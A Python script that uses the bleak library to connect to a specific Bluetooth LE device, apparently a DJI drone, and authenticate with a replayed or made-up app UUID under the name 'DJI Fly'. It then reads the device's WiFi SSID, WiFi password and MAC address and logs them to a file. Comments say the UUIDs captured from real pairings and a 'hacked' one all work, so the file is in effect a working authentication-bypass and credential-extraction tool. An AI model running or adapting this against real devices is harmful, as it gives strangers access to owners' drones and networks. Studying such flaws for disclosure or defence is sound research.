"""
Authenticate via APP_IDENTIFY and retrieve WiFi credentials.
Sends APP_IDENTIFY with the client's UUID and app name to authorize this
BLE session, then get SSID and PSK. Log every request/response pair to JSON
"""


import asyncio
from bleak import BleakClient
import json
from datetime import datetime, timezone

from duml_codec import build_duml, parse_duml

ADDRESS = "58:B8:58:62:1F:11"
CHAR_UUID = "0000fff4-0000-1000-8000-00805f9b34fb"

# various attempt (they all work)
# last 2 are taken from real pairing with real devices
#trusted_UUID = b"hacked-UUID1"
trusted_UUID = b"62ad7ee2-427c-4663-9893-54ef7f4e"
#trusted_UUID = b"e43c12a3-1cdb-459c-a633-c9f3362f"
NAME = b"DJI Fly"

log = []       # timeStamp, dir, cmd, hex, answer for log file

# Auth commands
COMMANDS = [
    ("GET SSID", 0x07, 0x07),
    ("GET PSK",  0x07, 0x0e),
    ("GET MAC",  0x07, 0x0c),
]

STATUS = {
    0x00: "SUCCESS",
    0xE3: "format error",
    0xE4: "not authorized",
    0xDA: "error (auth)",
}


def time():
    return datetime.now(timezone.utc).isoformat()


# packet built as: UUID length + UUID + NAME length + name
def build_app_identify(seq):
    payload = bytes([len(trusted_UUID)]) + trusted_UUID + bytes([len(NAME)]) + NAME
    return build_duml(0x07, 0x45, payload=payload, seq=seq)


async def send(client, name, frame, expected_cmd_set, expected_cmd_id, seq, timeout=3):
    answer = asyncio.Future()

    def on_notify(sender, data):
        parsed = parse_duml(bytes(data))
        if not parsed.get("ok"):
            return
        cmdId_ok = (expected_cmd_id is None) or (parsed["cmd_id"] == expected_cmd_id)
        if parsed["cmd_set"] == expected_cmd_set and cmdId_ok and parsed["seq"] == seq and not answer.done():
            answer.set_result(parsed)

    # register to notifications
    await client.start_notify(CHAR_UUID, on_notify)

    log.append({"ts": time(), "dir": "tx", "name": name, "cmd_set": hex(expected_cmd_set),
                "cmd_id": hex(expected_cmd_id) if expected_cmd_id is not None else None, "hex": frame.hex()})

    # Send packet
    await client.write_gatt_char(CHAR_UUID, frame, response=False)

    # Wait for answer
    try:
        parsed = await asyncio.wait_for(answer, timeout=timeout)
        status = parsed["status"]
        meaning = STATUS.get(status, "unknown status")

        if name == "GET MAC":
            mac_bytes = parsed['payload'][1:]  # skip status byte
            payload_str = ":".join(f"{b:02x}" for b in mac_bytes)
        else:
            payload_str = parsed['payload']

            
        print(f"[{name:<8}] cmd_id_answer={hex(parsed['cmd_id'])}  "
              f"status={hex(status) if status is not None else None} ({meaning})  payload={payload_str}")
        log.append({"ts": time(), "dir": "rx", "name": name, "parsed": {
            k: (v.hex() if isinstance(v, bytes) else v) for k, v in parsed.items()
        }})

        if name == "APP_IDENTIFY" and payload_str[1] == 0x02:
            print("\nHold power button for 3s to pair new UUID")    # hold until lights change
            await asyncio.sleep(5)

        return parsed
    
    except asyncio.TimeoutError:
        log.append({"ts": time(), "dir": "rx", "name": name, "parsed": None, "error": "timeout"})
        print(f"[{name}] No answer within {timeout}s")
        return None
    
    finally:
        await client.stop_notify(CHAR_UUID)


async def main():
    seq = 1

    async with BleakClient(ADDRESS) as client:
        print(f"Connected: {client.is_connected}\n")

        frame = build_app_identify(seq)
        print(f"sent payload: {frame.hex()}")
        answer_identify = await send(client, "APP_IDENTIFY", frame, 0x07, None, seq)
        seq += 1
        await asyncio.sleep(1)

        if not answer_identify or answer_identify["status"] != 0x00:
            print("\nAPP_IDENTIFY failed")
            return

        print("\nsend auth commands:")
        for name, cmd_set, cmd_id in COMMANDS:
            await send(client, name, build_duml(cmd_set, cmd_id, seq=seq), cmd_set, cmd_id, seq)
            seq += 1
            await asyncio.sleep(1)

    # save log in json file
    with open("auth_log.json", "w") as f:
        json.dump(log, f, indent=2)

if __name__ == "__main__":
    asyncio.run(main())